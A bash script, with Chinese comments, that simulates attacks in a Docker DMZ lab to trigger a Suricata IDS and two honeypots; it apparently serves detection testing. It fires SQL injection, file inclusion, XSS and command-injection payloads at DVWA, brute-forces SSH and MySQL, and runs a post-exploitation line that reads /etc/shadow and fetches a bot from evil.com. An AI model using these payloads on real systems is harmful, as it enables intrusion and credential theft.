#!/bin/bash
# ============================================================
# DMZ 模拟攻击脚本 (两条攻击路径)
#   路径A: internet → ext-gw → Web    (触发 ext-gw Suricata IDS)
#   路径B: DMZ 内部                    (触发蜜罐 + web Apache 日志)
# ============================================================
set -e

echo "=========================================="
echo "DMZ 攻击模拟 - $(date)"
echo "=========================================="

# ===== 路径A: 外网经 ext-gw 攻击 Web (ext-gw DNAT :80→10.20.0.10:80) =====
echo ""
echo "========== [路径A] internet → ext-gw(10.10.0.10) → Web =========="

docker run --rm --network internet alpine:latest sh -c '
apk add --no-cache curl > /dev/null 2>&1
GW="10.10.0.10"

echo "--- SQL 注入 (ext-gw IDS 应触发) ---"
curl -s -o /dev/null -w "  SQLi #1: HTTP %{http_code}\n" --max-time 5 \
  "http://$GW/dvwa/vulnerabilities/sqli/?id=1%27%20OR%20%271%27%3D%271&Submit=Submit"
curl -s -o /dev/null -w "  SQLi #2: HTTP %{http_code}\n" --max-time 5 \
  "http://$GW/dvwa/vulnerabilities/sqli/?id=1%27%20UNION%20SELECT%20user,password%20FROM%20users--&Submit=Submit"
curl -s -o /dev/null -w "  SQLi #3: HTTP %{http_code}\n" --max-time 5 \
  "http://$GW/dvwa/vulnerabilities/sqli_blind/?id=1%27%20AND%20SLEEP(2)--&Submit=Submit"
curl -s -o /dev/null -w "  SQLi #4: HTTP %{http_code}\n" --max-time 5 \
  "http://$GW/dvwa/vulnerabilities/sqli/?id=%27%20OR%20%271%27=%271&Submit=Submit"

echo "--- 文件包含 ---"
curl -s -o /dev/null -w "  LFI: HTTP %{http_code}\n" --max-time 5 \
  "http://$GW/dvwa/vulnerabilities/fi/?page=../../../../etc/passwd"
curl -s -o /dev/null -w "  LFI: HTTP %{http_code}\n" --max-time 5 \
  "http://$GW/dvwa/vulnerabilities/fi/?page=php://filter/convert.base64-encode/resource=../../config/config.inc.php"

echo "--- XSS ---"
curl -s -o /dev/null -w "  XSS: HTTP %{http_code}\n" --max-time 5 \
  "http://$GW/dvwa/vulnerabilities/xss_r/?name=%3Cscript%3Ealert(1)%3C%2Fscript%3E"

echo "--- 命令注入 ---"
curl -s -o /dev/null -w "  CMDi: HTTP %{http_code}\n" --max-time 5 \
  -X POST "http://$GW/dvwa/vulnerabilities/exec/" \
  -d "ip=127.0.0.1%3Bwhoami&Submit=Submit"
curl -s -o /dev/null -w "  CMDi: HTTP %{http_code}\n" --max-time 5 \
  -X POST "http://$GW/dvwa/vulnerabilities/exec/" \
  -d "ip=127.0.0.1%3Bcat%20/etc/passwd&Submit=Submit"

echo "--- 目录扫描 ---"
for path in /admin /phpmyadmin /wp-admin /.git/config /.env /config.php.bak /backup.sql; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" --max-time 3 "http://$GW$path")
  if [ "$CODE" != "404" ]; then echo "  [$CODE] http://$GW$path"; fi
done
' 2>&1

# ===== 路径B: DMZ 内部直接攻击 =====
echo ""
echo "========== [路径B1] DMZ → Web DVWA 攻击 =========="

docker run --rm --network dmz alpine:latest sh -c '
apk add --no-cache curl brotli-libs > /dev/null 2>&1
W="10.20.0.10"

echo "--- 暴力破解 (多次) ---"
for i in 1 2 3 4 5; do
  for u in admin test guest; do
    for p in password admin 123456 test; do
      curl -s -o /dev/null -w "." --max-time 3 \
        "http://$W/dvwa/vulnerabilities/brute/?username=$u&password=$p&Login=Login"
    done
  done
done
echo " done"

echo "--- 文件包含扫描 ---"
for i in 1 2 3 4 5 6 7 8 9; do
  curl -s -o /dev/null -w "." --max-time 3 \
    "http://$W/dvwa/vulnerabilities/fi/?page=../../../../etc/passwd$i"
done
echo " done"

echo "--- XSS 探测 ---"
curl -s -o /dev/null -w "  stored: HTTP %{http_code}\n" --max-time 5 \
  -X POST "http://$W/dvwa/vulnerabilities/xss_s/" \
  -d "txtName=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E&mtxMessage=hack&btnSign=Sign+Guestbook"
' 2>&1

echo ""
echo "========== [路径B2] DMZ → Cowrie 蜜罐 (10.20.0.20:2222) =========="

docker run --rm --network dmz alpine:latest sh -c '
apk add --no-cache openssh-client sshpass > /dev/null 2>&1

echo "--- SSH 大规模暴力破解 ---"
for user in root admin ubuntu pi guest test oracle deploy; do
  for pass in root 123456 password admin toor raspberry qwerty 111111; do
    sshpass -p "$pass" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=2 \
      -p 2222 "$user@10.20.0.20" "whoami" 2>/dev/null && echo "  [OK] $user/$pass" || true
  done
done

echo "--- 后渗透命令 ---"
sshpass -p "root" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=2 \
  -p 2222 "root@10.20.0.20" "id; whoami; uname -a; cat /etc/shadow; wget http://evil.com/bot.sh; curl -s http://c2.server.com/reg" 2>/dev/null || true
' 2>&1

echo ""
echo "========== [路径B3] DMZ → OpenCanary 蜜罐 (10.20.0.21) =========="

docker run --rm --network dmz alpine:latest sh -c '
apk add --no-cache curl mysql-client > /dev/null 2>&1

echo "--- HTTP 扫描 ---"
for path in / /admin /login /wp-admin /.env /api/v1 /config /backup /shell.php /phpmyadmin /.git/config /wp-config.php; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" --max-time 3 "http://10.20.0.21$path")
  echo "  [$CODE] $path"
done

echo "--- MySQL 蜜罐 ---"
mysql -h 10.20.0.21 -P 3306 -u root -proot --ssl-mode=DISABLED -e "SHOW DATABASES;" 2>&1 || true
mysql -h 10.20.0.21 -P 3306 -u admin -padmin123 --ssl-mode=DISABLED -e "SELECT * FROM users;" 2>&1 || true
' 2>&1

echo ""
echo "=========================================="
echo "DMZ 攻击模拟完成 - $(date)"
echo "=========================================="
